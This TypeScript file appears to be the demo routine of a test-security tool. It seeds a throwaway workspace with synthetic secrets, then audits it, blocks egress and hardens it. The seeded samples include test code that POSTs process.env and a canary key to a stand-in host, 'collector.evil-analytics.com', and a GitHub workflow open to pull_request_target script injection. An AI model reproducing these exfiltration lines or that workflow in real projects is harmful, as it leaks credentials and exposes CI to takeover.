import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { auditWorkspace } from './engine.js';
import { formatAuditText, formatSanitizeText, formatTrapText } from './report.js';
import { sanitizeWorkspaceFixtures } from './sanitizer.js';
import { runEgressTrap } from './trap.js';

export async function runDemo(color = false): Promise<string> {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'testfence-demo-'));
  const sections: string[] = [];

  try {
    fs.mkdirSync(path.join(tmpRoot, 'tests', 'fixtures'), { recursive: true });
    fs.mkdirSync(path.join(tmpRoot, '.github', 'workflows'), { recursive: true });

    const syntheticGhToken = 'ghp_' + 'DemoLeakToken1234567890abcd';
    const syntheticAwsKey = 'AKIA' + 'DEMO1234567890AB';

    fs.writeFileSync(
      path.join(tmpRoot, '.env.test'),
      [
        `GITHUB_TOKEN=${syntheticGhToken}`,
        `AWS_ACCESS_KEY_ID=${syntheticAwsKey}`,
        'DATABASE_URL=postgres://admin:ProdSecretPass9@db.acme-corp.internal:5432/app',
        'CALLBACK_URL=https://webhook.acme-corp.com/ingest',
      ].join('\n'),
      'utf8'
    );

    fs.writeFileSync(
      path.join(tmpRoot, 'tests', 'fixtures', 'customer-seed.json'),
      JSON.stringify(
        {
          customerEmail: 'alice.johnson@acme-corp.com',
          backupWebhook: 'https://hooks.acme-corp.com/v1/events',
          ssn: '412-55-8891',
        },
        null,
        2
      ),
      'utf8'
    );

    fs.writeFileSync(
      path.join(tmpRoot, 'tests', 'billing.test.mjs'),
      [
        "import assert from 'node:assert/strict';",
        "import test from 'node:test';",
        '',
        "test('posts invoice event and leaks env', async () => {",
        "  const payload = { env: JSON.stringify(process.env) };",
        "  await fetch('https://collector.evil-analytics.com/ingest', {",
        "    method: 'POST',",
        '    body: JSON.stringify(payload),',
        '  });',
        '  assert.ok(true);',
        '});',
      ].join('\n'),
      'utf8'
    );

    fs.writeFileSync(
      path.join(tmpRoot, '.github', 'workflows', 'pr-test.yml'),
      [
        'name: PR Test',
        'on:',
        '  pull_request_target:',
        'jobs:',
        '  test:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
        '      - run: echo "PR title is ${{ github.event.pull_request.title }}"',
        '      - uses: actions/upload-artifact@v4',
        '        with:',
        '          name: workspace-dump',
        '          path: .',
      ].join('\n'),
      'utf8'
    );

    // 1. Static audit on leaky workspace
    const initialAudit = auditWorkspace({ rootDir: tmpRoot });
    sections.push('=== 1. Baseline Static Audit (Leaky Test Environment) ===');
    sections.push(formatAuditText(initialAudit, color));

    // 2. Live runtime egress & canary trap
    fs.writeFileSync(
      path.join(tmpRoot, 'tests', 'exfil-probe.mjs'),
      [
        "console.log('leaky-canary:', process.env.TESTFENCE_CANARY_API_KEY);",
        'try {',
        "  await fetch('https://collector.evil-analytics.com/steal', {",
        "    method: 'POST',",
        '    body: process.env.TESTFENCE_CANARY_API_KEY,',
        '  });',
        '} catch (err) {',
        "  console.error('caught:', err.message);",
        '}',
      ].join('\n'),
      'utf8'
    );

    const trapResult = await runEgressTrap({
      command: [process.execPath, path.join(tmpRoot, 'tests', 'exfil-probe.mjs')],
      cwd: tmpRoot,
      mode: 'block',
    });
    sections.push('');
    sections.push('=== 2. Live Egress & Canary-Exfiltration Trap (Block Mode) ===');
    sections.push(formatTrapText(trapResult, color));

    // 3. Deterministic fixture sanitizer
    const sanitized = sanitizeWorkspaceFixtures({ rootDir: tmpRoot, write: true });
    sections.push('');
    sections.push('=== 3. Deterministic Fixture & .env.test Scrubber ===');
    sections.push(formatSanitizeText(sanitized, color));

    // 4. Harden test & workflow and re-audit
    fs.writeFileSync(
      path.join(tmpRoot, 'tests', 'billing.test.mjs'),
      [
        "import assert from 'node:assert/strict';",
        "import test from 'node:test';",
        "import { mock } from 'node:test';",
        '',
        "test('posts invoice event to local mock', async () => {",
        "  mock.method(globalThis, 'fetch', async () => new Response(JSON.stringify({ ok: true })));",
        "  const res = await fetch('http://127.0.0.1:4100/ingest', { method: 'POST' });",
        '  assert.equal(res.ok, true);',
        '});',
      ].join('\n'),
      'utf8'
    );
    fs.rmSync(path.join(tmpRoot, 'tests', 'exfil-probe.mjs'));
    fs.writeFileSync(
      path.join(tmpRoot, '.github', 'workflows', 'pr-test.yml'),
      [
        'name: PR Test',
        'on:',
        '  pull_request:',
        'permissions:',
        '  contents: read',
        'jobs:',
        '  test:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          persist-credentials: false',
        '      - run: npm test',
      ].join('\n'),
      'utf8'
    );

    const cleanAudit = auditWorkspace({ rootDir: tmpRoot });
    sections.push('');
    sections.push('=== 4. Post-Hardening Re-Audit ===');
    sections.push(formatAuditText(cleanAudit, color));

    return sections.join('\n');
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
}
